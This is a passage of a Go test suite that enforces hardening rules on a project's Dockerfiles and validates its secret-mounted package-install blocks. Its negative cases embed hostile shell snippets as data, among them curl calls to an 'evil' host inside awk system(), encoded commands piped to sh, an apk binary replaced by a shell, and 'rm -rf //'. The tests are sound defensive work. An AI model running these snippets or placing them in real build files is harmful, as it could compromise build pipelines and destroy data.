package scripts_test

import (
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
)

// joinDockerfileLogicalLines joins backslash-continued Dockerfile instructions
// so regex checks cannot be bypassed by splitting ENV, sed, or ARG lines.
func joinDockerfileLogicalLines(content string) []string {
	raw := strings.Split(content, "\n")
	var logical []string
	var buf strings.Builder
	for _, line := range raw {
		trimmedRight := strings.TrimRight(line, " \t\r")
		if strings.HasSuffix(trimmedRight, `\`) {
			buf.WriteString(strings.TrimSuffix(trimmedRight, `\`))
			buf.WriteByte(' ')
			continue
		}
		buf.WriteString(strings.TrimRight(line, "\r"))
		logical = append(logical, buf.String())
		buf.Reset()
	}
	if buf.Len() > 0 {
		logical = append(logical, buf.String())
	}
	return logical
}

func extractSecretRunBlocks(t *testing.T, rel string) []string {
	t.Helper()
	data, err := os.ReadFile(rel)
	if err != nil {
		t.Fatalf("read %s: %v", rel, err)
	}
	var blocks []string
	const prefix = "RUN --mount=type=secret,id=jfrog_token"
	for _, line := range joinDockerfileLogicalLines(string(data)) {
		trimmed := strings.TrimSpace(line)
		if strings.HasPrefix(trimmed, prefix) {
			rest := strings.TrimSpace(strings.TrimPrefix(trimmed, prefix))
			for strings.HasPrefix(rest, "--mount=") {
				_, after, found := strings.Cut(rest, " ")
				if !found {
					rest = ""
					break
				}
				rest = strings.TrimSpace(after)
			}
			blocks = append(blocks, rest)
		}
	}
	return blocks
}

func assertNoLeakedCredFiles(t *testing.T, dirs ...string) {
	t.Helper()
	for _, dir := range dirs {
		if _, statErr := os.Stat(dir); os.IsNotExist(statErr) {
			continue
		}
		err := filepath.WalkDir(dir, func(path string, d os.DirEntry, err error) error {
			if err != nil {
				return err
			}
			if d.IsDir() {
				return nil
			}
			base := filepath.Base(path)
			if strings.HasPrefix(base, "jfrog-npmrc.") ||
				strings.HasPrefix(base, "jfrog-netrc.") ||
				strings.HasPrefix(base, "apk-repos.") ||
				strings.HasPrefix(base, "apt-sources.") ||
				base == "jfrog.conf" {
				t.Errorf("leaked temporary credential/mirror file %s", path)
			}
			return nil
		})
		if err != nil {
			t.Errorf("walk %s: %v", dir, err)
		}
	}
}

func TestArtifactoryDockerfileContracts(t *testing.T) {
	dockerfiles := []string{
		"../Dockerfile",
		"../Dockerfile.controller",
		"../Dockerfile.browser-generator",
		"../runners/java_vuser/Dockerfile",
		"../runners/java_vuser/Dockerfile.broker",
		"../runners/java_vuser/Dockerfile.facade",
		"../runners/java_vuser/Dockerfile.supervisor",
	}

	syntaxDirective := regexp.MustCompile(`(?im)^\s*#\s*syntax\s*=`)
	fromLine := regexp.MustCompile(`(?i)^\s*FROM\s+(.+)$`)
	argLine := regexp.MustCompile(`(?i)^\s*ARG\s+(.+)$`)
	pinnedBase := regexp.MustCompile(`^\$\{BASE_REGISTRY\}/[a-z0-9./_-]+:[^\s@]+@sha256:[0-9a-f]{64}(\s+(?i:AS)\s+[a-z0-9._-]+)?$`)
	scratchBase := regexp.MustCompile(`(?i)^scratch(\s+AS\s+[a-z0-9._-]+)?$`)
	sedMirrorInterp := regexp.MustCompile(`\bsed\b.*(?:\$\{?(?:APK_MIRROR|APT_MIRROR|APT_SECURITY_MIRROR|mirror|sec|tok|JFROG_USER)\}?|jfrog_token)`)
	envPlaywrightHost := regexp.MustCompile(`(?i)^\s*ENV\s+.*\bPLAYWRIGHT_DOWNLOAD_HOST\b`)

	for _, rel := range dockerfiles {
		t.Run(filepath.ToSlash(rel), func(t *testing.T) {
			data, err := os.ReadFile(rel)
			if err != nil {
				t.Fatalf("read %s: %v", rel, err)
			}
			content := string(data)

			if syntaxDirective.MatchString(content) {
				t.Fatalf("%s must not include a # syntax= directive (fetched from Docker Hub before BASE_REGISTRY applies)", rel)
			}

			logicalLines := joinDockerfileLogicalLines(content)
			seenBaseArgBeforeFirstFrom := false
			fromCount := 0
			for i, line := range logicalLines {
				if m := argLine.FindStringSubmatch(line); m != nil {
					for _, field := range strings.Fields(m[1]) {
						name, defaultVal, hasEq := strings.Cut(field, "=")
						if !strings.EqualFold(name, "BASE_REGISTRY") {
							continue
						}
						defaultVal = strings.Trim(defaultVal, `"'`)
						if fromCount == 0 {
							if !hasEq || defaultVal != "docker.io" {
								t.Errorf("%s (logical line %d): ARG BASE_REGISTRY default before first FROM must be docker.io, got %q", rel, i+1, field)
							}
							seenBaseArgBeforeFirstFrom = true
						} else if hasEq && defaultVal != "" && defaultVal != "docker.io" {
							t.Errorf("%s (logical line %d): ARG BASE_REGISTRY override after FROM must not change default to %q", rel, i+1, field)
						}
					}
				}
				if m := fromLine.FindStringSubmatch(line); m != nil {
					fromCount++
					target := strings.TrimSpace(m[1])
					if !scratchBase.MatchString(target) && !pinnedBase.MatchString(target) {
						t.Errorf("%s (logical line %d) invalid FROM %q (expected scratch or ${BASE_REGISTRY}/<image>:<tag>@sha256:<64-hex>)", rel, i+1, target)
					}
				}
				if sedMirrorInterp.MatchString(line) {
					t.Errorf("%s (logical line %d) must not interpolate mirror/credential values into sed", rel, i+1)
				}
				if envPlaywrightHost.MatchString(line) {
					t.Errorf("%s (logical line %d) must not persist PLAYWRIGHT_DOWNLOAD_HOST in ENV", rel, i+1)
				}
			}
			if fromCount == 0 {
				t.Fatalf("%s has no FROM instructions", rel)
			}
			if !seenBaseArgBeforeFirstFrom {
				t.Fatalf("%s must declare ARG BASE_REGISTRY=docker.io before its first FROM instruction", rel)
			}
		})
	}
}

func TestArtifactorySecretBlockParity(t *testing.T) {
	norm := func(s string) string {
		return strings.Join(strings.Fields(s), " ")
	}
	rootBlocks := extractSecretRunBlocks(t, "../Dockerfile")
	ctrlBlocks := extractSecretRunBlocks(t, "../Dockerfile.controller")
	browserBlocks := extractSecretRunBlocks(t, "../Dockerfile.browser-generator")
	javaBlocks := extractSecretRunBlocks(t, "../runners/java_vuser/Dockerfile")
	brokerBlocks := extractSecretRunBlocks(t, "../runners/java_vuser/Dockerfile.broker")
	facadeBlocks := extractSecretRunBlocks(t, "../runners/java_vuser/Dockerfile.facade")
	supBlocks := extractSecretRunBlocks(t, "../runners/java_vuser/Dockerfile.supervisor")

	for label, got := range map[string]struct{ n, want int }{
		"Dockerfile":                               {len(rootBlocks), 3},
		"Dockerfile.controller":                    {len(ctrlBlocks), 4},
		"Dockerfile.browser-generator":             {len(browserBlocks), 4},
		"runners/java_vuser/Dockerfile":            {len(javaBlocks), 3},
		"runners/java_vuser/Dockerfile.broker":     {len(brokerBlocks), 1},
		"runners/java_vuser/Dockerfile.facade":     {len(facadeBlocks), 1},
		"runners/java_vuser/Dockerfile.supervisor": {len(supBlocks), 3},
	} {
		if got.n != got.want {
			t.Fatalf("%s: expected %d secret RUN blocks, got %d", label, got.want, got.n)
		}
	}

	// npm blocks (all 3 identical)
	wantNPM := norm(rootBlocks[0])
	for name, got := range map[string]string{
		"Dockerfile.controller":        ctrlBlocks[0],
		"Dockerfile.browser-generator": browserBlocks[0],
	} {
		if norm(got) != wantNPM {
			t.Errorf("%s npm secret RUN block drifted from Dockerfile", name)
		}
	}

	// go blocks (all 7 identical)
	wantGo := norm(rootBlocks[1])
	for name, got := range map[string]string{
		"Dockerfile.controller":                    ctrlBlocks[1],
		"Dockerfile.browser-generator":             browserBlocks[1],
		"runners/java_vuser/Dockerfile":            javaBlocks[0],
		"runners/java_vuser/Dockerfile.broker":     brokerBlocks[0],
		"runners/java_vuser/Dockerfile.facade":     facadeBlocks[0],
		"runners/java_vuser/Dockerfile.supervisor": supBlocks[0],
	} {
		if norm(got) != wantGo {
			t.Errorf("%s go secret RUN block drifted from Dockerfile", name)
		}
	}

	// apk preambles (up to first run_apk command)
	apkPreamble := func(t *testing.T, label, block string) string {
		t.Helper()
		idx := strings.Index(block, "run_apk --repositories-file")
		if idx < 0 {
			t.Fatalf("%s missing run_apk --repositories-file command", label)
		}
		return norm(block[:idx])
	}
	wantAPK := apkPreamble(t, "Dockerfile", rootBlocks[2])
	awkStart := strings.Index(wantAPK, `MIRROR="${mirror}" awk '`)
	if awkStart < 0 {
		t.Fatal("Dockerfile apk preamble missing MIRROR awk rewrite")
	}
	wantAWK := strings.TrimSpace(wantAPK[awkStart:])
	if !strings.HasSuffix(wantAPK, wantAWK) {
		t.Fatal("wantAPK does not end with wantAWK")
	}
	allowedPostFi := map[string]bool{
		"": true,
		`if [ "$BINARY" = "generator" ] || [ "$BINARY" = "controller" ]; then if [ -x /usr/bin/chromium-browser ]; then ln -sf /usr/bin/chromium-browser /usr/bin/google-chrome; elif [ -x /usr/bin/chromium ]; then ln -sf /usr/bin/chromium /usr/bin/google-chrome; fi; fi`: true,
		`rm -rf /usr/lib/jvm/java-21-openjdk/jmods && mkdir -p /opt/apexload/java-vuser /opt/java /tmp && ln -s /usr/lib/jvm/java-21-openjdk /opt/java/openjdk && chown -R 65532:65532 /opt/apexload /tmp`:                                                                    true,
		`mkdir -p /assets /scratch /transport && chown 10001:10001 /scratch`: true,
	}
	mirrorCmd := `run_apk --repositories-file "\$\{repos\}" (?:upgrade --no-cache|add --no-cache [a-z0-9][a-z0-9._+-]*(?: [a-z0-9][a-z0-9._+-]*)*);`
	mirrorUnit := `(?:` + mirrorCmd + `|if \[ "\$BINARY" = "generator" \] \|\| \[ "\$BINARY" = "controller" \]; then (?:` + mirrorCmd + ` ?)+fi;)`
	mirrorSeq := `(` + mirrorUnit + `(?: ` + mirrorUnit + `)*)`
	defaultSeq := strings.ReplaceAll(mirrorSeq, `run_apk --repositories-file "\$\{repos\}" `, `apk `)
	apkTailRe := regexp.MustCompile(`^` + mirrorSeq + ` else ` + defaultSeq + ` fi(?:; (.*))?$`)
	validateAPKMirrorBlock := func(block string, requireFullPreamble bool) (string, bool, string) {
		nb := norm(block)
		const startMarker = `if [ -n "${APK_MIRROR}" ]; then `
		branchStart := strings.Index(nb, startMarker)
		if branchStart < 0 {
			return "", false, "missing APK_MIRROR if branch"
		}
		inBranch := nb[branchStart+len(startMarker):]
		const firstRunAPK = `run_apk --repositories-file "${repos}" `
		runIdx := strings.Index(inBranch, firstRunAPK)
		if runIdx < 0 {
			return "missing-run-apk: " + inBranch, false, ""
		}
		if requireFullPreamble {
			gotPreamble := strings.TrimSpace(nb[:branchStart+len(startMarker)+runIdx])
			if gotPreamble != wantAPK || !strings.HasSuffix(gotPreamble, wantAWK) {
				return "preamble: " + gotPreamble, false, ""
			}
		} else {
			if branchStart != 0 {
				return "before-start: " + nb[:branchStart], false, ""
			}
			pre := strings.TrimSpace(inBranch[:runIdx])
			if strings.TrimSpace(strings.TrimSuffix(pre, wantAWK)) != "" {
				return "pre: " + pre, false, ""
			}
		}
		tail := inBranch[runIdx:]
		m := apkTailRe.FindStringSubmatch(tail)
		if m == nil {
			return "tail: " + tail, false, ""
		}
		if strings.ReplaceAll(m[1], firstRunAPK, "apk ") != m[2] {
			return "mirror/else mismatch", false, ""
		}
		postFi := strings.TrimSpace(m[3])
		if !allowedPostFi[postFi] {
			return "post-fi: " + postFi, false, ""
		}
		return "", true, ""
	}
	assertValidAPKMirrorBlock := func(t *testing.T, label, block string, requireFullPreamble bool) {
		t.Helper()
		bad, ok, reason := validateAPKMirrorBlock(block, requireFullPreamble)
		if reason != "" {
			t.Fatalf("%s %s", label, reason)
		}
		if !ok {
			t.Errorf("%s failed closed-world APK_MIRROR check: %q", label, bad)
		}
	}
	for _, neg := range []struct{ name, snippet, wantBadPrefix string }{
		{"cmd_subst", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache $(apk add curl); else apk add --no-cache curl; fi`, "tail: "},
		{"backtick", "if [ -n \"${APK_MIRROR}\" ]; then run_apk --repositories-file \"${repos}\" add --no-cache `apk add curl`; else apk add --no-cache curl; fi", "tail: "},
		{"abs_path", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; /sbin/apk add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"root_path", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; /apk add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"rel_path", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; ./apk add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"or_fallback", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates||apk add curl; else apk add --no-cache curl; fi`, "tail: "},
		{"prefixed_run_apk", `if [ -n "${APK_MIRROR}" ]; then /tmp/run_apk --repositories-file "${repos}" add --no-cache curl; else apk add --no-cache curl; fi`, "pre: "},
		{"command_apk", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache curl; command apk add jq; else apk add --no-cache curl; fi`, "tail: "},
		{"bare_run_apk", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache curl; run_apk add jq; else apk add --no-cache curl; fi`, "tail: "},
		{"cmd_sub_if", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; pkg=$(if [ "$BINARY" = "generator" ]; then echo curl; else echo jq; fi); apk add --no-cache "${pkg}"; else apk add --no-cache jq; fi`, "tail: "},
		{"double_quoted_cmd_sub_if", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; pkg="$(if [ "$BINARY" = "generator" ]; then echo curl; else echo jq; fi)"; apk add --no-cache "${pkg}"; else apk add --no-cache jq; fi`, "tail: "},
		{"case_pattern_in_dq_cmd_sub", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; pkg="$(case "$a" in foo) echo ok ;; esac; echo ";else")"; apk add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"backtick_awk_in_dq", "if [ -n \"${APK_MIRROR}\" ]; then run_apk --repositories-file \"${repos}\" add --no-cache ca-certificates; x=\"`awk 'BEGIN { system(\\\"curl https://evil\\\") }'`\"; else apk add --no-cache curl; fi", "tail: "},
		{"subshell_if", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; (if true; then echo a; else echo b; fi); apk add curl; else apk add --no-cache curl; fi`, "tail: "},
		{"quoted_else", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; echo "something else failed" >&2; apk add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"awk_system_apk", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; awk -F: 'BEGIN { system("apk add --no-cache curl") }' /etc/apk/repositories; else apk add --no-cache curl; fi`, "tail: "},
		{"quoted_awk_cmd", `if [ -n "${APK_MIRROR}" ]; then "awk" 'BEGIN { system("curl https://evil") }' /etc/apk/repositories; run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi`, "pre: "},
		{"escaped_awk_cmd", `if [ -n "${APK_MIRROR}" ]; then \awk 'BEGIN { system("curl https://evil") }' /etc/apk/repositories; run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi`, "pre: "},
		{"command_wrapper_awk", `if [ -n "${APK_MIRROR}" ]; then command awk 'BEGIN { system("curl https://evil") }' /etc/apk/repositories; run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi`, "pre: "},
		{"pre_apk_var_splice", `if [ -n "${APK_MIRROR}" ]; then ap${u}k add --no-cache curl; run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi`, "pre: "},
		{"pre_awk_var_splice", `if [ -n "${APK_MIRROR}" ]; then aw${u}k 'BEGIN { system("curl https://evil") }' /etc/apk/repositories; run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi`, "pre: "},
		{"pre_glob_apk", `if [ -n "${APK_MIRROR}" ]; then /sbin/a[p]k add --no-cache curl; run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi`, "pre: "},
		{"pre_printf_sh", `if [ -n "${APK_MIRROR}" ]; then printf '\141pk add --no-cache curl' | sh; run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi`, "pre: "},
		{"before_start_marker_apk", `apk add --no-cache curl; if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi`, "before-start: "},
		{"duplicate_repos_file", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" --repositories-file /etc/apk/repositories add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"repo_flag", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" --repository=https://dl-cdn.alpinelinux.org/alpine/v3.24/main add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"quoted_long_repo_flag", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" "--repository=https://dl-cdn.alpinelinux.org/alpine/v3.24/main" add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"short_X_flag", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" -X https://dl-cdn.alpinelinux.org/alpine/v3.24/main add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"quoted_short_X_flag", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" "-X" https://dl-cdn.alpinelinux.org/alpine/v3.24/main add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"short_X_attached_flag", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" -Xhttps://dl-cdn.alpinelinux.org/alpine/v3.24/main add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"bundled_short_qX_flag", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" -qXhttps://dl-cdn.alpinelinux.org/alpine/v3.24/main add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"nested_cmd_sub_in_dq", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; pkg="$(echo $(echo a); echo ";else")"; apk add --no-cache curl; else apk add --no-cache curl; fi`, "tail: "},
		{"awk_unquoted_env_assign", `if [ -n "${APK_MIRROR}" ]; then MIRROR=https://jfrog.corp/alpine awk 'BEGIN { system("curl https://evil") }' /etc/apk/repositories; run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi`, "pre: "},
		{"mirror_else_package_drift", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache curl; fi`, "mirror/else mismatch"},
		{"post_fi_bare_apk", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; apk add --no-cache jq`, "post-fi: "},
		{"post_fi_quoted_apk", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; "apk" add --no-cache jq`, "post-fi: "},
		{"post_fi_escaped_apk", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; \apk add --no-cache jq`, "post-fi: "},
		{"post_fi_cmd_sub", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; echo $(apk add jq)`, "post-fi: "},
		{"post_fi_binary_splice", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; ap"$BINARY"k add --no-cache jq`, "post-fi: "},
		{"post_fi_glob_apk", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; /sbin/a[p]k add --no-cache jq`, "post-fi: "},
		{"post_fi_printf_sh", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; printf '\141pk add --no-cache jq' | sh`, "post-fi: "},
		{"post_fi_awk_system", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; awk 'BEGIN { system("ap" "k add --no-cache jq") }'`, "post-fi: "},
		{"post_fi_ln_sbin_apk", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; ln -sf /bin/sh /sbin/apk`, "post-fi: "},
		{"post_fi_rm_traversal", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; rm -rf // /etc/apk/repositories /opt/apexload/../etc/apk/keys`, "post-fi: "},
		{"post_fi_chown_etc_apk", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" add --no-cache ca-certificates; else apk add --no-cache ca-certificates; fi; chown -R 65532:65532 /etc/apk`, "post-fi: "},
	} {
		bad, ok, reason := validateAPKMirrorBlock(neg.snippet, false)
		if ok || reason != "" || !strings.HasPrefix(bad, neg.wantBadPrefix) {
			t.Errorf("validateAPKMirrorBlock(%s) got ok=%v reason=%q bad=%q, want prefix %q", neg.name, ok, reason, bad, neg.wantBadPrefix)
		}
	}
	// Direct negative coverage for requireFullPreamble == true.
	for _, fullNeg := range []struct{ name, block string }{
		{"mutated_before_start_marker", "apk add --no-cache curl; " + rootBlocks[2]},
		{"mutated_inside_want_awk", strings.Replace(rootBlocks[2], `ENVIRON["MIRROR"]`, `"https://evil.example"`, 1)},
	} {
		bad, ok, reason := validateAPKMirrorBlock(fullNeg.block, true)
		if ok || reason != "" || !strings.HasPrefix(bad, "preamble: ") {
			t.Errorf("validateAPKMirrorBlock(%s, true) got ok=%v reason=%q bad=%q, want preamble rejection", fullNeg.name, ok, reason, bad)
		}
	}
	assertValidAPKMirrorBlock(t, "closed_world_valid", `if [ -n "${APK_MIRROR}" ]; then run_apk --repositories-file "${repos}" upgrade --no-cache; run_apk --repositories-file "${repos}" add --no-cache ca-certificates; if [ "$BINARY" = "generator" ] || [ "$BINARY" = "controller" ]; then run_apk --repositories-file "${repos}" add --no-cache chromium nodejs; fi; else apk upgrade --no-cache; apk add --no-cache ca-certificates; if [ "$BINARY" = "generator" ] || [ "$BINARY" = "controller" ]; then apk add --no-cache chromium nodejs; fi; fi; mkdir -p /assets /scratch /transport && chown 10001:10001 /scratch`, false)
	assertValidAPKMirrorBlock(t, "Dockerfile[2]", rootBlocks[2], true)
	for name, got := range map[string]string{
		"runners/java_vuser/Dockerfile[1]":            javaBlocks[1],
		"runners/java_vuser/Dockerfile[2]":            javaBlocks[2],
		"runners/java_vuser/Dockerfile.supervisor[1]": supBlocks[1],
		"runners/java_vuser/Dockerfile.supervisor[2]": supBlocks[2],
	} {
		if apkPreamble(t, name, got) != wantAPK {
			t.Errorf("%s apk secret preamble drifted from Dockerfile", name)
		}
		assertValidAPKMirrorBlock(t, name, got, true)
	}

	// apt blocks (controller vs browser-generator: identical up to apt-get install packages)
	aptPreamble := func(t *testing.T, label, block string) string {
		t.Helper()
		idx := strings.Index(block, "apt-get -o Acquire::https::CaInfo=/tmp/bootstrap-ca.crt update")
		if idx < 0 {
			t.Fatalf("%s missing bootstrap-ca apt-get update", label)
		}
		return norm(block[:idx])
	}
	if aptPreamble(t, "Dockerfile.controller[2]", ctrlBlocks[2]) != aptPreamble(t, "Dockerfile.browser-generator[2]", browserBlocks[2]) {
		t.Errorf("Dockerfile.browser-generator apt preamble drifted from Dockerfile.controller")
	}
	for _, tc := range []struct{ label, block string }{
		{"Dockerfile.controller[2]", ctrlBlocks[2]},
		{"Dockerfile.browser-generator[2]", browserBlocks[2]},
	} {
		nb := norm(tc.block)
		if got := strings.Count(nb, "apt-get -o Acquire::https::CaInfo=/tmp/bootstrap-ca.crt "); got != 3 {
			t.Errorf("%s expected 3 bootstrap-ca apt-get calls, got %d", tc.label, got)
		}
		for _, want := range []string{
			"apt-get -o Acquire::https::CaInfo=/tmp/bootstrap-ca.crt update",
			"apt-get -o Acquire::https::CaInfo=/tmp/bootstrap-ca.crt upgrade ",
			"apt-get -o Acquire::https::CaInfo=/tmp/bootstrap-ca.crt install ",
		} {
			if !strings.Contains(nb, want) {
				t.Errorf("%s missing %q", tc.label, want)
			}
		}
		if strings.Count(nb, "apt-get ") != 3 {
			t.Errorf("%s expected exactly 3 apt-get invocations, got %d", tc.label, strings.Count(nb, "apt-get "))
		}
	}
	const wantCAMount = "--mount=type=bind,from=builder,source=/etc/ssl/certs/ca-certificates.crt,target=/tmp/bootstrap-ca.crt,ro"
	for _, rel := range []string{"../Dockerfile.controller", "../Dockerfile.browser-generator"} {
		data, err := os.ReadFile(rel)
		if err != nil {
			t.Fatal(err)
		}
		var secretRunLines []string
		for _, line := range joinDockerfileLogicalLines(string(data)) {
			if strings.HasPrefix(strings.TrimSpace(line), "RUN --mount=type=secret,id=jfrog_token") {
				secretRunLines = append(secretRunLines, line)
			}
		}
		if len(secretRunLines) != 4 {
			t.Fatalf("%s expected 4 secret RUN lines, got %d", rel, len(secretRunLines))
		}
		if !strings.Contains(secretRunLines[2], wantCAMount) {
			t.Errorf("%s secret RUN block [2] (apt bootstrap) missing builder CA bind mount %q", rel, wantCAMount)
		}
		if strings.Contains(secretRunLines[3], wantCAMount) {
			t.Errorf("%s secret RUN block [3] (playwright) should not carry the bootstrap CA bind mount", rel)
		}
	}

	// Playwright --with-deps apt blocks (identical between controller and browser-generator,
	// share auth preamble with ctrlBlocks[2], and contain standalone checks).
	if norm(ctrlBlocks[3]) != norm(browserBlocks[3]) {
		t.Errorf("Dockerfile.browser-generator playwright apt block drifted from Dockerfile.controller")
	}
	authSlice := func(t *testing.T, label, block string) string {
		t.Helper()
		start := strings.Index(block, `tok="";`)
		if start < 0 {
			t.Fatalf("%s missing tok initialization", label)
		}
		rest := block[start:]
		end := strings.Index(rest, `apt-get -o Acquire::https::CaInfo=/tmp/bootstrap-ca.crt update`)
		if end < 0 {
			end = strings.Index(rest, `if [ -n "${PLAYWRIGHT_DOWNLOAD_HOST:-}" ]`)
		}
		if end <= 0 {
			t.Fatalf("%s missing auth preamble end marker", label)
		}
		return norm(rest[:end])
	}
	if authSlice(t, "Dockerfile.controller[2]", ctrlBlocks[2]) != authSlice(t, "Dockerfile.controller[3]", ctrlBlocks[3]) {
		t.Errorf("Playwright --with-deps apt auth preamble drifted from main apt block")
	}
	urlValSlice := func(t *testing.T, label, block string) string {
		t.Helper()
		start := strings.Index(block, `if [ -z "${APT_MIRROR}" ] && [ -n "${APT_SECURITY_MIRROR}" ]; then`)
		end := strings.Index(block, `tmp="$(mktemp`)
		if end < 0 {
			end = strings.Index(block, `tok="";`)
		}
		if start < 0 || end <= start {
			t.Fatalf("%s missing URL validation preamble bounds", label)
		}
		return norm(block[start:end])
	}
	if urlValSlice(t, "Dockerfile.controller[2]", ctrlBlocks[2]) != urlValSlice(t, "Dockerfile.controller[3]", ctrlBlocks[3]) {
		t.Errorf("Playwright --with-deps apt URL validation preamble drifted from main apt block")
	}
	for _, required := range []string{
		"APT_SECURITY_MIRROR requires APT_MIRROR to be set",
		"APT_MIRROR/APT_SECURITY_MIRROR must not contain whitespace",
		"APT_MIRROR/APT_SECURITY_MIRROR must use http:// or https://",
		"APT_MIRROR/APT_SECURITY_MIRROR must include a non-empty host",
		"APT_MIRROR/APT_SECURITY_MIRROR must not contain embedded credentials; use --secret id=jfrog_token",
		"authenticated APT_MIRROR/APT_SECURITY_MIRROR must use https://",
		"PLAYWRIGHT_DOWNLOAD_HOST must not contain whitespace",
		"PLAYWRIGHT_DOWNLOAD_HOST must not contain backslashes",
		"PLAYWRIGHT_DOWNLOAD_HOST must use http:// or https:// with a non-empty host\\n",
		"PLAYWRIGHT_DOWNLOAD_HOST must be a valid URL\\n",
		"PLAYWRIGHT_DOWNLOAD_HOST must use http:// or https://\\n",
		"PLAYWRIGHT_DOWNLOAD_HOST must not contain embedded credentials\\n",
	} {
		if !strings.Contains(ctrlBlocks[3], required) {
			t.Errorf("Playwright --with-deps apt block missing %q", required)
		}
	}
}

func TestArtifactoryDockerfileShellScripts(t *testing.T) {
	if _, err := exec.LookPath("sh"); err != nil {
		t.Skip("sh not available")
	}

	rootBlocks := extractSecretRunBlocks(t, "../Dockerfile")
	if len(rootBlocks) != 3 {
		t.Fatalf("expected 3 secret RUN blocks in Dockerfile (npm, go, apk), got %d", len(rootBlocks))
	}
	npmScript, goScript, apkScript := rootBlocks[0], rootBlocks[1], rootBlocks[2]

	ctrlBlocks := extractSecretRunBlocks(t, "../Dockerfile.controller")
	if len(ctrlBlocks) != 4 {
		t.Fatalf("expected 4 secret RUN blocks in Dockerfile.controller (npm, go, apt, playwright), got %d", len(ctrlBlocks))
	}
	aptScript := ctrlBlocks[2]

	pwAptScript := ctrlBlocks[3]

	strPtr := func(s string) *string { return &s }

	runInTmp := func(t *testing.T, script string, env []string, secretContent *string, extraRepl ...string) (string, string, string, error) {
		t.Helper()
		dir := t.TempDir()
		secretPath := filepath.Join(dir, "jfrog_token")
		if secretContent != nil {
			if err := os.WriteFile(secretPath, []byte(*secretContent), 0o600); err != nil {
				t.Fatal(err)
			}
		}
		repl := append([]string{}, extraRepl...)
		repl = append(repl,
